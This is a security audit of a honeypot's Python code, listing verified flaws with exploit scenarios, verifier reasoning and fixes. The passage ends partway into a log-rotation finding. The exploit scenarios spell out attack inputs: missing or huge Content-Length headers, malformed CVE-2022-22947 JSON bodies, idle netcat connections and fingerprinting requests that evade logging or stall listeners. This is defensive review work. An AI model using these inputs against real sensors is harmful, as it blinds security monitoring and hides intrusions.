# Security Audit — secres-dilepis

**Scanned:** 2026-08-09T19:15Z · 26 files across 5 directories
**Researchers:** 4 · **Findings verified:** 14/17 (39 raw blocks consolidated to 17 distinct) · **After dedup:** 13

## Summary

The most critical defects let an unauthenticated attacker defeat the honeypot's core function with a single request: a POST without a valid Content-Length crashes the handler before any detection record is written (complete log evasion, and the same unvalidated header enables port-blinding and memory-exhaustion attacks), one idle TCP connection per port permanently stalls the single-threaded, timeout-less listeners, and a slightly malformed CVE-2022-22947 payload makes the detection engine abort, misclassify, or drop the record while injecting non-JSON lines into the threat-intel feed. Severity breakdown: 3 HIGH, 8 MEDIUM, 2 LOW; 3 findings were rejected in adversarial verification and 1 was merged as a duplicate.

---
## [HIGH] Unvalidated Content-Length: crash-evades logging, unbounded read blinds port

`dilepis-image/dilepis/request.py:18` · detection-evasion / unhandled-exception + honeypot-blinding / unbounded-allocation · confidence 0.98

*(Merged finding: the crash defect at line 18 and the unbounded/blocking read at line 19 share one root cause — the attacker-supplied Content-Length header is used without any validation — and one fix resolves both.)*

### Impact

Any attacker can send a POST request that the honeypot silently fails to record, defeating the entire purpose of the system: exploit traffic delivered without a valid Content-Length is invisible to the security team consuming the detection feed (complete detection evasion for all POST-based CVE rules — 6 of 8). The same unvalidated header also lets a single request permanently blind a honeypot port (blocking read that never completes) or kill the whole process via memory exhaustion, with entrypoint.sh's fixed 60-second restart sleep turning each crash into a repeatable blind window.

### Description

`Request.__init__` does `int(handler.headers.get('Content-Length'))` for every POST. If the header is absent, `get()` returns None and `int(None)` raises TypeError; if it is non-numeric (e.g. `abc`) or the request uses chunked Transfer-Encoding (no Content-Length), the same crash occurs via ValueError/TypeError. This happens in `Dilepis.process_request` (dilepis.py:54), BEFORE `Engine.scan` and its try/except, so the exception propagates out of `do_POST`, socketserver prints a traceback to stderr, the connection is dropped, and no JSON detection record is ever emitted.

On the next line, `handler.rfile.read(content_len)` reads exactly the attacker-declared Content-Length with no upper bound and no socket timeout: (1) declare `Content-Length: 999999999999` and send no body — `read()` blocks forever on the timeout-less socket, and since HTTPServer (not ThreadingHTTPServer) serves each port from one thread, the entire port stops processing requests; (2) declare a multi-gigabyte length and actually stream the body — the entire body is buffered in memory (plus a second full-size copy from `decode('latin-1')`), causing OOM of the container/host (no mem_limit in docker-compose.yml); (3) declare `Content-Length: -1` — `read(-1)` reads until EOF, blocking until the attacker chooses to close.

### Exploit scenario

Attacker sends `POST /ctrlt/DeviceUpgrade_1 HTTP/1.1` to port 37215 (the real Huawei exploit path) but omits the Content-Length header, sending the payload with `Transfer-Encoding: chunked`. `int(None)` raises TypeError before any rule runs; the exploitation attempt produces zero log output. Alternatively, the attacker sends `Content-Length: 1000000000000` with no body and keeps the socket open — port 80 is blinded indefinitely — or streams gigabytes until the OOM killer fires, gaining a scheduled, repeatable 60-second blackout per restart.

### Preconditions

- None — exploitable against the default deployment with one unauthenticated request/connection

### How to fix

The security property is twofold: every accepted request must produce a detection record regardless of header malformation, and no single connection may consume unbounded time or memory. In `Request.__init__`, parse Content-Length defensively — treat a missing, non-numeric, or negative value as length 0, and clamp the read to a small maximum (e.g. 64 KB, ample for every mimicked exploit payload). Additionally catch residual exceptions in `Dilepis.process_request` so any parsing failure still publishes an ERROR-verdict record with the captured request metadata. Pair with a handler timeout (see the listener-timeout finding) so a stalled body read aborts.

### Adversarial verification

**Verdict:** TRUE_POSITIVE (confidence: 9/10) — Unauthenticated POST without a numeric Content-Length crashes the handler before any rule (including the catch-all `unknown` logger) executes, suppressing the JSON detection record for arbitrary exploit attempts; no protection exists anywhere on the path.

Verifier reasoning (crash path, verbatim):

> **Code verification (request.py:18)** — `HTTPMessage.get('Content-Length')` returns `None` when the header is absent → `int(None)` raises `TypeError`. A non-numeric value (`Content-Length: abc`) raises `ValueError`. Confirmed exactly as the scanner described.
>
> **Attack surface trace** — Caller chain: `Dilepis.do_POST` (dilepis.py:86-89) → `process_request` (line 53-54) → `Request(self, 'POST')`. There is **no try/except anywhere on this path**. The only exception handler in the pipeline is inside `Engine.scan` (detection/engine.py:36-52), which runs *after* `Request` construction at dilepis.py:54 — it never sees this exception. Python's `http.server.BaseHTTPRequestHandler` does not validate or pre-read the body; it dispatches to `do_POST` after parsing only the request line and headers. Any unauthenticated remote client sending `POST <path> HTTP/1.1` without a `Content-Length` header (e.g., using `Transfer-Encoding: chunked`) reaches the sink. `docker-compose.yml` publishes ports 80, 443, and 37215 (the Huawei CVE-2017-17215 rule port) directly to the internet.
>
> **Protections hunted — none found.** Grep across the repo shows request.py:18-19 is the **only** Content-Length handling; no upstream validation, no middleware, no other guard. The engine's design is to log **every** request: the catch-all `unknown` rule emits a JSON record even for unmatched requests (engine.py:54-55). The crash suppresses even this fallback record — so the request leaves zero trace in the stdout JSON-lines product (only a Python traceback on stderr via `socketserver.handle_error`). The server process survives, so this is not a full DoS — but that's irrelevant: the in-scope impact is per-request detection-record suppression.
>
> **Exploit feasibility** — Concrete and trivial: an attacker sends `POST /ctrlt/DeviceUpgrade_1 HTTP/1.1` to port 37215 with `Transfer-Encoding: chunked` (or `Content-Length: abc`, or simply no body headers). `TypeError` fires at request.py:18 before any rule — including the path-based CVE-2017-17215 match, which needs no body — can run. The probe/exploit attempt is completely absent from the honeypot's detection log. This can be exploited both incidentally (real exploit tools using chunked encoding) and deliberately. No preconditions, no auth.

**Verdict (merged unbounded-read defect):** TRUE_POSITIVE (confidence: 9/10) — unauthenticated single-connection attacker fully controls Content-Length reaching an unbounded, timeout-less blocking read on a single-threaded-per-port HTTPServer; wedges or OOMs the honeypot and blinds detection logging, with no mitigating control anywhere in the live code.

Verifier reasoning (unbounded read, verbatim):

> **Code verification (sink)** — request.py:17-20: no upper bound on `content_len`, no clamp against negative values. `Content-Length: -1` → `rfile.read(-1)` = read-to-EOF (blocks until the attacker closes). `int()` accepts arbitrarily large values; `read(N)` on a socket-backed buffered reader blocks until N bytes arrive or EOF. The full body is buffered in memory and then decoded to a second full-size `str` copy (`latin-1` maps 1:1, so ~2x the declared size resident), and later serialized again by `json.dumps` in `publisher`.
>
> **Attack surface trace** — `do_POST` → `process_request('POST')` → `Request(self, 'POST')` → the sink. No auth, no validation anywhere upstream. `dilepis.py:109` instantiates plain `HTTPServer` (not `ThreadingHTTPServer`). Each port gets exactly one `serve_forever` thread, which processes connections serially — one blocked `rfile.read` freezes the entire port: no responses and no detection log lines for any subsequent scan on that port.
>
> **Protections hunt (all negative)** — Grep across the image and compose file for `timeout`, max-length, `mem_limit`, `ThreadingHTTPServer`: zero hits in the live code. The handler class sets no `timeout` attribute, so the socketserver default (`None`) applies — the blocking read never times out. `docker-compose.yml` has no `mem_limit`/`deploy.resources`, so the OOM variant hits the host's OOM killer; `restart: always` plus `entrypoint.sh`'s `sleep 1m` between relaunches gives a repeatable ~60s+ blackout per kill. The `try/except` in `engine.scan` does not help — the block happens in `Request.__init__`, before `scan` is even called.
>
> **Minor scanner inaccuracy (immaterial)** — The description's "copied again into the report dict" is slightly off — `get_dict()` does a shallow `dict()` copy, so the body string is referenced, not duplicated there. The real second copy is the `latin-1` decode (and a third during `json.dumps`). This does not change the conclusion.
>
> **Exclusion check** — Not volumetric DoS: a single connection with one crafted header wedges a port indefinitely — this is unbounded blocking/allocation triggered by specific input, explicitly in scope.

---
## [HIGH] Malformed JSON in CVE-2022-22947 POST evades or corrupts detection

`dilepis-image/dilepis/detection/rules/CVE_2022_22947.py:29` · detection-evasion / unvalidated JSON parsing · confidence 0.97

### Impact

An attacker exploiting Spring Cloud Gateway can trivially cause the rule that targets that exact CVE to throw, so the attack is either logged as generic UNKNOWN or not logged at all, and the JSON log feed gets a non-JSON line injected. The one rule built to catch this exploit is defeated by a one-byte change to the payload.

### Description

Line 29 calls `json.loads(request.post_body)` with no try/except; invalid JSON raises JSONDecodeError. Even valid JSON crashes it: a JSON array (line 32 `req_expl['filters']` TypeError), an object without `filters` (KeyError), non-dict filter entries (AttributeError on `.get`), or `{"filters":[{"name":"AddResponseHeader","args":{}}]}` where `exploit_str` is None and line 35 `re.findall(..., None)` raises TypeError. The exception is caught in `Engine.scan` (engine.py:51), which aborts all remaining rules, prints a plain-text line to stdout, and — depending on nondeterministic rule iteration order — either downgrades the event to UNKNOWN or leaves `unknown_repport` as None so scan returns `[None]` and `process_request` crashes on `None.get()`, emitting no record whatsoever.

### Exploit scenario

Attacker POSTs `/actuator/gateway/routes/x` on port 80 with body `{}` (valid JSON, no filters key) or `{"filters":[{"name":"AddResponseHeader","args":{}}]}`. The rule raises, `[!] @scan_request Unexpected exception...` is printed into the JSON-lines feed, and the EXPLOITATION record with the extracted command is never produced. The attacker's fleet-wide campaign against this CVE is invisible to analysts.

### Preconditions

- None — exploitable against default deployment with one unauthenticated POST to a public path on port 80

### How to fix

The property is that a detection rule must never raise on attacker-controlled bytes. In `Cve_2022_22947.parse_request`, wrap the JSON parse and traversal in try/except, verify the parsed body is a dict and `filters` is a list of dicts, and guard `exploit_str` for None before `re.findall`; on any parse failure still return a Report (path match alone is a strong signal) with the raw body preserved for analysis.

### Adversarial verification

**Verdict:** TRUE_POSITIVE (confidence: 9/10) — Unauthenticated, attacker-controlled POST body reaches unguarded `json.loads`/dict access/`re.findall(None)`; the resulting exception aborts all rules in `Engine.scan`, downgrades or entirely suppresses the detection record, and corrupts the JSON-lines feed — with zero upstream validation on any path.

Verifier reasoning (verbatim):

> **The flagged code (CVE_2022_22947.py, lines 25-44)** — Every crash path claimed by the scanner is real, verified line by line: Line 29 `json.loads(request.post_body)` — no try/except; invalid JSON raises `JSONDecodeError`. Body `{}` → `req_expl['filters']` raises `KeyError` (line 32). Body `[]` (JSON array) → `TypeError` on `req_expl['filters']`. Body `{"filters":["x"]}` → `AttributeError` (`str.get`) at line 33. Body `{"filters":[{"name":"AddResponseHeader","args":{}}]}` → `exploit_str` is `None`, `re.findall(pattern, None)` raises `TypeError` at line 35.
>
> **Reachability** — `dilepis.py` binds port 80 (rule declares `port = 80`), `do_POST` → `process_request` → `Engine.scan` → `parse_request`. `request.py` only does `post_body.decode('latin-1')` (never fails, no validation). Any unauthenticated POST to `/actuator/gateway/routes*` reaches line 29 with fully attacker-controlled body. No auth, no sanitization anywhere upstream.
>
> **Blast radius** — `engine.py` line 36-52: the `try` wraps the loop over ALL rules, so one rule's exception aborts every remaining rule. Then line 54-55: `detections = [unknown_repport]`. Two outcomes depending on `glob()`-derived dict insertion order (filesystem-dependent, not sorted): (1) `unknown` rule already ran → event downgraded to a generic UNKNOWN record; the EXPLOITATION verdict and extracted command are never logged. (2) `unknown` had not run → `scan` returns `[None]`; in `dilepis.py` line 58, `None.get('response_text', None)` raises `AttributeError` inside `do_POST` — socketserver's `handle_error` swallows it (server survives), but **no record at all** is emitted for the request. Additionally, line 52 of `engine.py` prints `[!] @scan_request Unexpected exception: ...` to stdout — the same stream as the JSON-lines feed, injecting a non-JSON line into the detection log.
>
> **Protections hunted for** — none found. The `except` in `Engine.scan` prevents a process crash but is exactly the mechanism that suppresses the detection record; it is not a mitigation of the finding, it's the failure mode. The recent commit history ("check to make sure all EXPLOITATIONs have at least an empty string command", hardened CVE-2023-1389 detection) shows robust per-request records are the intended design, so this is not intended behavior.
>
> **Exclusion check** — this is a honeypot whose product is the JSON-lines detection log; input-triggered suppression of detection records is explicitly in scope. A real attacker probing CVE-2022-22947 with a slightly non-canonical payload silently disappears from analyst visibility, and can deliberately craft such payloads to blind the honeypot to their campaign.

---

## [HIGH] No socket timeout on single-threaded servers; idle connection blinds port

`dilepis-image/dilepis/dilepis.py:109` · honeypot-blinding / missing timeouts on single-threaded listener · confidence 0.95

### Impact

An attacker (or even an accidental slow client) can halt all detection on a port indefinitely by opening a connection and sending nothing. On the HTTPS port the stall happens even earlier, inside the TLS accept, before any handler runs. Detection continuity — a core asset of this system — is lost with zero effort and no crash, so neither the restart loop nor docker restart recovers.

### Description

`main()` builds plain `HTTPServer(('', port), Dilepis)` instances — single-threaded serve_forever per port — and the Dilepis handler never sets the `timeout` class attribute, so `BaseHTTPRequestHandler.handle()` blocks forever in `readline()` waiting for a request line that never arrives. For the HTTPS listener, `ssl.wrap_socket(..., server_side=True)` on line 112 wraps the LISTENING socket, so the TLS handshake executes inside `accept()` in the serve_forever thread itself (`do_handshake_on_connect` defaults True); a client that completes the TCP handshake but never sends a ClientHello stalls the accept loop before a handler is even created.

### Exploit scenario

Attacker runs `nc honeypot 80`, `nc honeypot 37215`, and a raw TCP connect to 443, keeping the sockets open. Each port's single server thread blocks in readline()/TLS handshake forever. All subsequent scanning and exploitation traffic against the honeypot receives no response and generates no log entries, permanently blinding the sensor until manual restart.

### Preconditions

- None — one idle unauthenticated TCP connection per port

### How to fix

The property is that no connection may hold a listener beyond a bounded time. Set `timeout = <a few seconds>` as a class attribute on Dilepis so `handle()` aborts idle connections, use `ThreadingHTTPServer` (daemon_threads=True) instead of `HTTPServer` in `main()`, and replace listening-socket `ssl.wrap_socket` with an `SSLContext` wrapping accepted connections (or handshake under a per-connection timeout) so a stalled TLS handshake cannot block the accept loop.

### Adversarial verification

**Verdict:** TRUE_POSITIVE (confidence: 9/10) — single-threaded HTTPServer per port with no handler timeout and TLS handshake inside accept(); one idle unauthenticated TCP connection per exposed port permanently blocks that listener, suppressing all detection logging with no watchdog or restart path to recover.

Verifier reasoning (verbatim):

> **The flagged code (`dilepis.py`)** — Line 109: `HTTPServer(('', port), Dilepis)` — plain `socketserver.TCPServer`-based synchronous server, not `ThreadingHTTPServer` and no `ThreadingMixIn`. Each port gets exactly one daemon thread running `serve_forever()` (lines 114-116), and requests are handled inline in that thread. The `Dilepis` handler (line 34) never sets the `timeout` class attribute; `StreamRequestHandler.timeout` defaults to `None`, so `BaseHTTPRequestHandler.handle_one_request()`'s `self.rfile.readline(65537)` blocks indefinitely on a connection that sends nothing. One `nc honeypot 80` (or 37215) freezes that port's only serving thread forever. Line 112: `ssl.wrap_socket(httpd.socket, ..., server_side=True)` wraps the **listening** socket. `SSLSocket.accept()` performs the TLS handshake inside `accept()` (with `do_handshake_on_connect=True` default, no timeout), so a raw TCP connect to 443 that never sends a ClientHello stalls the accept loop itself — the port is blinded before a handler even exists. (A handshake *failure* would be caught — `SSLError` is an `OSError`, which `_handle_request_noblock` swallows — but an idle-open connection just blocks.) Bonus stall vector confirming the pattern: `request.py` line 19 does `handler.rfile.read(content_len)` for POSTs — a request declaring `Content-Length: N` and sending fewer bytes blocks forever too.
>
> **Reachability** — `docker-compose.yml` publishes 80, 443, 37215 directly to the internet (this is a honeypot, so exposure is the point). `engine.list_ports_https()` confirms one single-threaded listener per port. No auth, no precondition beyond one TCP connect per port.
>
> **Hunted for protections — found none.** No `timeout` attribute, no `settimeout`, no `ThreadingHTTPServer`, no SO_RCVTIMEO anywhere in the codebase. No reverse proxy or socat wrapper in front (Dockerfile ENTRYPOINT runs `dilepis.py` directly). `docker-compose.yml` `restart: always` and the `entrypoint.sh` `while true` loop only restart on process **exit**; a blocked thread never exits the process. There is no container healthcheck and no external watchdog. The blocked state persists indefinitely: with no read timeout, only an attacker-sent FIN/RST releases the thread, and the attacker controls that.
>
> **Impact and exclusion check** — Detections are only emitted from the request handler (`publisher` at line 44 → stdout → the JSON log). A blocked listener produces zero log lines, so three idle connections (one per port) silently and permanently blind the sensor — exactly the "stall that suppresses detection records" impact explicitly ruled in-scope. This is not volumetric DoS: a single specific idle connection per port causes unbounded blocking. Corroboration: the repo's own prior analysis at `prior-analysis/fix_PSIRT-136_AI-2_threaded-server-timeouts.diff` already drafted a fix for this exact issue.

---
## [MEDIUM] Password field extracted with username regex; passwords never captured

`dilepis-image/dilepis/detection/rules/CVE_2022_30023.py:36` · intel-corruption (wrong credential extraction regex) · confidence 1.0

### Impact

Every credential-harvesting record from the Tenda HG9 login rule stores the username in both the user and password fields, silently discarding the actual passwords attackers submit. Analysts consuming the feed get corrupted credential intelligence with no error indicating the loss.

### Description

Line 36 reuses the pattern `r'username=(.*?)(?:&|$)'` for `password_matches` (copy-paste of line 32) instead of matching the password parameter (public CVE-2022-30023 PoCs use `psd=`), so `report.password` is always set to the username value. Real attacker passwords in POSTs to `/boaform/admin/formLogin` are never recorded in the structured field (they survive only inside the raw post_body). Minor related issue on line 49: only a `%3B`-prefixed separator is stripped from the pingAddr command.

### Exploit scenario

A Mirai variant POSTs `username=admin&psd=S3cretPass` to `/boaform/admin/formLogin`. The published LOGIN record contains user='admin', password='admin'. The credential-stuffing wordlist intelligence that this rule exists to gather is permanently lost for every such event.

### Preconditions

- None to trigger; impact is on log consumers of the LOGIN records

### How to fix

The property is that the logged password must be the value the attacker submitted as the password. In `Cve_2022_30023.parse_request`, change the second regex to match the exploit's actual password parameter name (the public CVE-2022-30023 PoCs use `psd=`), i.e. `r'psd=(.*?)(?:&|$)'`, and consider URL-decoding both captured values.

### Adversarial verification

**Verdict:** TRUE_POSITIVE (confidence: 9/10) — line 36 duplicates the username regex, so every LOGIN record from external POSTs to /boaform/admin/formLogin publishes password=username, systematically falsifying the credential intelligence this honeypot exists to capture; no protection or alternate extraction path exists.

Verifier reasoning (verbatim):

> **The bug (line 36)** — Line 36 is a verbatim copy of line 32. `report.password` is therefore always assigned the *username* value. There is no regex for the actual password parameter (public CVE-2022-30023 PoCs against the Boa `/boaform/admin/formLogin` endpoint send `username=admin&psd=<password>`; the `psd` parameter is never matched anywhere in this rule — a grep across all rules confirms no `psd` extraction exists in the codebase).
>
> **Reachability (fully traced)** — `dilepis.py` binds HTTPServer on all interfaces; `do_POST()` → `process_request()` → `Request(self, 'POST')` reads the attacker-controlled body. `engine.py:38` calls `rule.parse_request(request)` for every loaded rule on the matching port (80). Any external POST to `/boaform/admin/formLogin` hits the flawed branch; the resulting Report dict (with the falsified password field) is merged and emitted via `publisher()` as the JSON LOGIN record.
>
> **No protections exist.** There is no upstream normalization, no alternate password extraction path, and no consumer-side correction. The only mitigating fact is that `request.get_dict()` copies `__dict__`, so the raw `post_body` string does appear in the published record — a diligent downstream consumer could re-parse it, but the structured `password` field that the LOGIN veredict exists to populate is wrong 100% of the time (it always mirrors `user`).
>
> **Scope check** — This is not a crash, not DoS, not dead code, and not intended design — this honeypot's product is the fidelity of captured credentials, and every LOGIN record from this rule carries a falsified password. The secondary note (line 49 stripping only a `%3B` prefix from pingAddr) is real but cosmetic; the primary finding stands on the password regex alone.

---

## [MEDIUM] do_HEAD always crashes; HEAD requests get no response ever

`dilepis-image/dilepis/dilepis.py:77` · honeypot-fingerprinting / unhandled-exception (HEAD handler bug) · confidence 0.97

### Impact

Any scanner can identify this host as broken/fake with a single HEAD request, because the connection is always dropped with zero response bytes — behavior no real embedded web server exhibits. Once fingerprinted, attackers avoid the honeypot and it stops producing intelligence.

### Description

`do_HEAD` calls `self.prepare_response_headers()` with no argument, but the method signature requires `custom_response`; every HEAD request therefore raises TypeError after `process_request` returns (the detection record IS published first). The client receives no status line, no headers — just a connection abort (plus a stderr traceback server-side). This is a deterministic, protocol-level tell distinguishing the honeypot from the mimicked D-Link/Cisco/Huawei devices, which answer HEAD normally.

### Exploit scenario

A botnet operator's scanner sends `HEAD / HTTP/1.1` to candidate targets before wasting exploits. Real Archer/RV320 devices return 200 with headers; this host resets the connection every time. The operator flags the IP as a honeypot and blacklists it across the botnet, permanently ending its intelligence value.

### Preconditions

- None — single unauthenticated HEAD request

### How to fix

The property is that the honeypot's wire behavior must be indistinguishable from the mimicked device. In `Dilepis.do_HEAD`, capture the Response returned by `process_request('HEAD')` and pass it to `prepare_response_headers(custom_resp)` exactly as `do_GET` does (omitting the body write).

### Adversarial verification

**Verdict:** TRUE_POSITIVE (confidence: 10/10) — line 77 calls `prepare_response_headers()` without the required `custom_response` argument, so every unauthenticated HEAD request deterministically ends in a TypeError and a zero-byte connection abort, a trivially scannable tell that distinguishes the honeypot from the real devices it mimics.

Verifier reasoning (verbatim):

> **The code** — Line 47: `def prepare_response_headers(self, custom_response: Response) -> None:` — one required positional parameter, no default. Line 77: `self.prepare_response_headers()` — called with zero arguments inside `do_HEAD`, and the return value of `process_request('HEAD')` on line 76 is discarded. Compare `do_GET`/`do_POST`/`do_DELETE` (lines 80-95), which correctly pass `custom_resp`. This is an unambiguous `TypeError` on every HEAD request. There is only one copy of this file in the repo; no override or monkey-patch exists.
>
> **Reachability** — `http.server.BaseHTTPRequestHandler.handle_one_request` dispatches any `HEAD` request line to `do_HEAD` via `getattr(self, 'do_' + command)`. The servers bind `('', port)` for every port declared by the rules, with no authentication. A single unauthenticated `HEAD / HTTP/1.1` triggers it, on both HTTP and HTTPS listeners.
>
> **Nothing prevents reaching line 77** — `Request.__init__` does nothing HEAD-specific and writes nothing to the socket. `Engine.scan` wraps all rule execution in a broad `except Exception`, so no rule can raise past it, and rules only return report dicts — nothing writes response bytes. The detection JSON is published to stdout *before* the crash, so the honeypot logs the probe but never answers it. No try/except anywhere around the `do_HEAD` body.
>
> **Consequence** — the TypeError propagates out of `do_HEAD` → `handle_one_request` → socketserver's `_handle_request_noblock`, which calls `handle_error` (traceback to stderr) and `shutdown_request`. The client receives **zero bytes** — deterministically, on every HEAD request. The process survives, so the behavior is stable and repeatable forever.
>
> **Counterarguments considered and rejected** — "Maybe do_HEAD is never called": HEAD dispatch is automatic in http.server; no filtering exists upstream. "Maybe an exception handler swallows it and sends a default response": handle_one_request only catches socket timeouts; socketserver's handler closes the connection without sending anything. "Maybe crash-with-no-security-impact": the impact here is not the crash itself but the deterministic protocol-level fingerprint, which the finding context explicitly defines as a security asset violation.

---

## [MEDIUM] Engine error path returns [None] and prints non-JSON to stdout

`dilepis-image/dilepis/detection/engine.py:51` · detection-evasion / log-feed-corruption (unsafe error path) · confidence 0.9

### Impact

When any rule raises on attacker input, the engine both corrupts the machine-readable stdout log feed and can hand back `[None]`, which crashes the HTTP handler so no record is emitted at all. This converts any single buggy rule into a system-wide detection-evasion and intel-corruption primitive. Startup banners in `main()` land in the same NDJSON file on every restart.

### Description

The except at line 51 prints `[!] @scan_request Unexpected exception: ...` via bare `print()` — the same stdout stream that `Dilepis.publisher` uses for JSON-lines detection records and that entrypoint.sh appends into `/dilepis/logs/dilepis.json`, so downstream JSONL consumers receive an unparseable line. It also aborts the loop, skipping all not-yet-run rules including possibly `unknown`. If `unknown` had not yet run (rule order comes from unsorted `glob()`), lines 54-55 set `detections = [None]`, and `process_request` (dilepis.py:58) calls `.get` on None, raising AttributeError — the request is then never logged and the connection is dropped with no response. `main()` additionally prints non-JSON startup banners to the same stdout (dilepis.py:106, 123).

### Exploit scenario

Attacker triggers any rule exception (e.g. the CVE_2022_22947 JSON crash) on port 80. Depending on glob() directory order, either a bare `[!] ...` line is injected into the JSON feed (breaking strict JSONL parsers or SIEM ingestion) or scan returns `[None]` and the handler dies silently. Either outcome degrades or destroys the detection record for that attack.

### Preconditions

- A rule that raises on attacker input (at least one such rule exists today: CVE_2022_22947)

### How to fix

The property is that `scan()` always returns publishable dicts and stdout carries only JSON records. In `Engine.scan`, route diagnostics to stderr (or a JSON-formatted ERROR record), catch exceptions per-rule inside the loop so remaining rules still run, and guarantee a non-None fallback report (synthesize an ERROR/UNKNOWN report if `unknown_repport` is None) before returning. Route `main()`'s startup banners to stderr as well.

### Adversarial verification

**Verdict:** TRUE_POSITIVE (confidence: 9/10) — one unauthenticated malformed POST to port 80 raises inside CVE_2022_22947, and engine.py:51-55 then both injects a non-JSON line into the stdout-appended JSONL detection feed and suppresses/misclassifies (or crashes the handler for) the exploitation record; no upstream validation or per-rule isolation exists.

Verifier reasoning (verbatim):

> **The sink (engine.py:36-55)** — `Engine.scan` wraps the entire rule loop in one try/except. On any rule exception it prints `'[!] @scan_request Unexpected exception: {why}'` via bare `print()` (line 52) and falls out of the loop, skipping all remaining rules. If no detection was appended and `unknown` had not yet run, `detections = [unknown_repport]` becomes `[None]` (lines 54-55).
>
> **Stdout is the detection feed** — `Dilepis.publisher` (dilepis.py:44) emits detection records as `print(json.dumps(data))` to stdout, and `entrypoint.sh` runs `python3 dilepis.py >> /dilepis/logs/dilepis.json`. There is no separation of diagnostics from the JSONL product — the `[!]` line lands directly in `dilepis.json` as an unparseable line. (Startup banners at dilepis.py:106/123 also go there.)
>
> **The trigger exists and is trivially attacker-reachable** — `CVE_2022_22947.parse_request` runs on any `POST /actuator/gateway/routes*` to port 80 and offers three independent, unauthenticated one-request triggers (malformed JSON, missing `filters` key, `args` without `value`).
>
> **Consequence trace** — Rule order comes from unsorted `glob('detection/rules/*.py')` (engine.py:17) — dict insertion order is filesystem-dependent, and `unknown.py` is the only rule guaranteed loaded on every port. Two outcomes, both bad: (1) `unknown` had not yet run when the exception fires: no port-80 rule matches `/actuator/gateway/routes` except the crashing one, so `detections == []` → `[None]` → `process_request` calls `None.get('response_text', ...)` (dilepis.py:58) → AttributeError → socketserver drops the connection, **the attack is never published at all**, plus the `[!]` line is in the feed. (2) `unknown` ran first: the exploitation attempt is logged only as verdict UNKNOWN — the EXPLOITATION record with the command payload is suppressed/misclassified, plus the `[!]` non-JSON line still corrupts the JSONL feed.
>
> **Protections hunted for** — No upstream input validation; no per-rule exception isolation — the single try/except spans the whole loop; no stdout/stderr separation; not dead code (scan is called on every request). Git history corroborates this bug class is live: recent commits hardened CVE_2023_1389's parsing, but CVE_2022_22947's remains unguarded.

---
## [MEDIUM] Python stdlib Server banner, error pages, and unlogged HTTP methods

`dilepis-image/dilepis/dilepis.py:34` · honeypot-fingerprinting / detection-gap (stdlib defaults leak) · confidence 0.9

### Impact

Every response advertises that this is a Python http.server, not an embedded router, letting attackers identify and avoid the honeypot with one request. Additionally, any request using a method other than HEAD/GET/POST/DELETE is answered by the stdlib and never logged, creating a silent detection gap for PUT/PATCH/OPTIONS-delivered exploits.

### Description

The Dilepis handler never overrides `server_version`/`sys_version`, so `send_response` emits `Server: BaseHTTP/0.6 Python/3.x.y` on every reply — incompatible with the mimicked Huawei/D-Link/Cisco firmware (each rule's `banner` field exists but is never wired up). It also never overrides `protocol_version` (responses are HTTP/1.0) or `send_error`/`error_message_format`, so unsupported methods (PUT, OPTIONS, TRACE, arbitrary verbs) and malformed request lines return the distinctive Python DOCTYPE error page via 501/400. Because no `do_PUT`/`do_OPTIONS` etc. exist, such requests bypass `process_request` entirely — no detection record is emitted for them. The default index.html is an empty HTML skeleton served 200 for every unknown path, unlike any real device.

### Exploit scenario

A scanner issues `GET / HTTP/1.1` and reads `Server: BaseHTTP/0.6 Python/3.10.12` — instant honeypot identification. Alternatively an attacker delivers an exploit via `PUT /ping.ccp` or a custom verb: the stdlib replies 501 with the Python error page and the honeypot logs nothing.

### Preconditions

- None — single unauthenticated request

### How to fix

The property is protocol-level indistinguishability plus universal logging. On the Dilepis class: set `server_version`/`sys_version` to the mimicked device banner (wire up the rules' unused `banner` field), set `protocol_version = 'HTTP/1.1'` if the mimicked devices use it, override `send_error`/`error_message_format` with device-realistic error bodies, and add a catch-all for other methods so every request is logged through `process_request`.

### Adversarial verification

**Verdict:** TRUE_POSITIVE (confidence: 9/10) — Every response leaks the Python stdlib Server banner (no override exists, banner field is dead code), and requests with any verb other than GET/POST/DELETE/HEAD bypass the detection pipeline entirely, producing no log record; both trivially reachable by a single unauthenticated internet request.

Verifier reasoning (verbatim):

> **Server banner leak — CONFIRMED.** `Dilepis` subclasses `BaseHTTPRequestHandler` and its `__init__` only calls `super().__init__`. A repo-wide grep for `server_version`, `sys_version`, `version_string`, `protocol_version`, `send_error`, `error_message_format` returns zero overrides. `prepare_response_headers` (line 47-51) calls `self.send_response(code)`, which in the stdlib automatically emits `Server: BaseHTTP/0.6 Python/3.x.y` and a `Date` header before any custom headers. No rule injects a Server header either — the only `response_headers` set anywhere in the rules is a Set-Cookie in CVE_2019_1652.py:35. So every single response on every port advertises the Python stdlib server, directly contradicting the mimicry effort elsewhere (the HTTPS listener even loads a spoofed `ssl/dlink_certificate.pem`, proving covertness is intended design).
>
> **`banner` field dead — CONFIRMED.** `Rule.banner` is declared in rule.py:12 and set to None in all rules; grep shows no consumer anywhere. The mechanism to wire per-device banners exists but is unimplemented.
>
> **HTTP/1.0 + Python error pages — CONFIRMED.** `protocol_version` is never overridden, so the stdlib default `"HTTP/1.0"` applies — responses read `HTTP/1.0 200 OK`, unlike real Huawei/D-Link/Cisco/TP-Link firmware httpds. `send_error`/`error_message_format` are untouched, so 501/400 replies carry the distinctive stdlib DEFAULT_ERROR_MESSAGE DOCTYPE page.
>
> **Unlogged method classes — CONFIRMED, and this is the material security gap.** Only `do_HEAD`, `do_GET`, `do_POST`, `do_DELETE` exist (dilepis.py:75-95). For any other verb, stdlib `handle_one_request` finds no `do_*` method and calls `send_error(501)` itself — `process_request` → `engine.scan` → `publisher` (the JSON stdout detection pipeline) is never reached. Malformed request lines likewise get a stdlib 400. The honeypot emits **no detection record** for these request classes.
>
> **Empty index.html — CONFIRMED.** A 7-line empty HTML skeleton returned with 200 for every path not matched by a CVE rule — no real embedded device serves this.
>
> **Protections hunted, none found** — No reverse proxy or header-rewriting layer in Dockerfile/docker-compose.yml/entrypoint.sh; no rule, subclass, or config anywhere sets a Server header or a do_PUT-style catch-all; not dead code (production entrypoint); not intended design — the per-rule banner field, the D-Link TLS certificate, and mimicked response bodies show the operators intend device impersonation; the stdlib banner defeats it on every reply.

---

## [MEDIUM] cp-then-truncate rotation loses detection records in race window

`readme.md:20` · log-rotation-race / record-loss · confidence 0.8

### Impact

Detection records written between the copy and the truncation are permanently destroyed every two hours, so the product (a complete detection feed) is silently lossy. An attacker who knows the schedule can time real exploitation to coincide with rotation and have the evidence destroyed. Rotated copies also accumulate forever with no size cap or pruning.

### Description

